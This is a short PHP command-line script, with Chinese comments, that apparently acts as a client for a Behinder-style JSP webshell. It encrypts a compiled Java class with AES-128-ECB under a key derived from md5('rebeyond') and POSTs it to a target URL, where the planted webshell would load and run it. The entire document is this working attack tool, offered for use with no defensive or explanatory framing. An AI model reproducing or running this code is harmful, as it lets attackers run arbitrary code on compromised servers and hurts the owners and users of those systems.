<?php
// JSP 协议发射器：body = base64(AES-128-ECB(key, payload_class_bytes)) 一行 POST
// 用法: php jsp_send.php <url> <class文件路径>
if ($argc < 3) { fwrite(STDERR, "用法: php jsp_send.php <url> <payload.class>\n"); exit(1); }
list(, $url, $clsPath) = $argv;
$key = substr(md5("rebeyond"), 0, 16);
$cls = file_get_contents($clsPath);
$body = base64_encode(openssl_encrypt($cls, "AES-128-ECB", $key, OPENSSL_RAW_DATA));
$ctx = stream_context_create(array("http" => array(
    "method" => "POST",
    "header" => "Content-Type: application/octet-stream\r\n",
    "content" => $body,
    "timeout" => 25,
    "ignore_errors" => true,
)));
$resp = @file_get_contents($url, false, $ctx);
echo "resp=" . var_export($resp, true) . "\n";
